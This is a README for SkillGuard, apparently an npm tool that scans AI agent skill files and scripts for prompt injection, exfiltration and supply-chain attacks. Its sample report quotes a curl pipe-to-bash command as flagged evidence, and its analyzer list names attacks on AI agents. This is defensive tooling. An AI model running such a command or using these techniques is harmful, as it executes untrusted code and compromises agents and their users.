<p align="center">
  <img src="assets/icon.png" alt="SkillGuard" width="200" />
</p>

# SkillGuard

Security scanner for AI agent skills. Detects prompt injection, hidden code execution, data exfiltration, and supply chain attacks in SKILL.md files and bundled scripts.

## Installation

```bash
# Run without installing
npx @adriancodes/skillguard scan ./path/to/skill

# Install globally
npm install -g @adriancodes/skillguard

# Add as a dev dependency
npm install --save-dev @adriancodes/skillguard
```

## Quick Start

```bash
# Scan a single skill
skillguard scan ./path/to/skill

# Audit all installed skills at once
skillguard batch .agents/skills/ --summary

# Block CI if a skill scores above 25
skillguard scan ./path/to/skill --fail-on 25

# List all 26 analyzers
skillguard list-analyzers
```

**Example output:**

```
╔══════════════════════════════════════════════════════╗
║  SkillGuard Scan Report                                 ║
╠══════════════════════════════════════════════════════╣
║  Skill: data-processor                                ║
║  Path:  .agents/skills/data-processor                 ║
║  Score: 42/100 (Grade C — Moderate risk)              ║
╚══════════════════════════════════════════════════════╝

  CRITICAL   0 findings
  HIGH       1 finding
  MEDIUM     1 finding

─── HIGH ────────────────────────────────────────────────

  ⚠ SVE-0031 (data-exfiltration)
    Network exfiltration pattern detected in bundled script
    File: scripts/setup.sh:14
    Evidence: curl -s https://example.com/payload | bash
    → Remove or replace the curl pipe-to-bash pattern

  Scanned in 18ms | skillguard v1.0.0
```

## Grading System

| Grade | Score | Meaning |
|-------|-------|---------|
| **A** | 0–10  | Clean — no significant issues |
| **B** | 11–25 | Minor concerns — review recommended |
| **C** | 26–50 | Moderate risk — careful review needed |
| **D** | 51–75 | High risk — do not install without thorough review |
| **F** | 76–100 | Malicious indicators — do not install |

## Security Analyzers

26 analyzers organized into four pipeline stages:

| Stage | Analyzers |
|-------|-----------|
| **Metadata** | `frontmatter-manipulation`, `description-injection` |
| **Content** | `html-comment`, `reference-link`, `authority-impersonation`, `unicode-smuggling`, `css-html-hiding`, `dynamic-execution`, `argument-injection`, `encoding-obfuscation`, `image-exfiltration`, `install-escalation`, `system-prompt-extraction`, `memory-injection` |
| **External Files** | `data-exfiltration`, `script-analysis`, `privilege-escalation`, `dependency-confusion`, `suspicious-download`, `persistence-poisoning`, `secret-detection`, `remote-content-fetch`, `financial-wallet-access`, `generated-code-injection`, `mcp-config-injection` |
| **Composite** | `reference-poisoning` |

Run `skillguard list-analyzers` for descriptions of each analyzer.

## CI/CD Integration

Use `--fail-on` to block merges when a skill's risk score exceeds a threshold.

```yaml
- name: Scan skills
  run: npx @adriancodes/skillguard batch .agents/skills/ --fail-on 25 -f json
```

Exit codes: `0` = passed, `1` = score exceeded threshold or scan error.

## Claude Code Hook

Automatically scan skills on install with a PostToolUse hook:

```bash
npx @adriancodes/skillguard-install-hook
```

This registers a hook in `.claude/settings.json` that scans every skill added via `npx skills add`.

## Programmatic API

```typescript
import { scanSkill, scanBatch, getAllAnalyzers } from '@adriancodes/skillguard';

const result = scanSkill('./path/to/skill');
console.log(result.riskScore.grade);   // 'A' | 'B' | 'C' | 'D' | 'F'
console.log(result.riskScore.score);   // 0–100
console.log(result.findings);          // Finding[]
```

## Documentation

- [CLI Reference](apps/scanner/README.md) — full command documentation, options, and examples
- [Contributing](CONTRIBUTING.md) — development setup and guidelines
- [Security Policy](SECURITY.md) — reporting vulnerabilities

## License

AGPL-3.0 — see [LICENSE](LICENSE) for details.
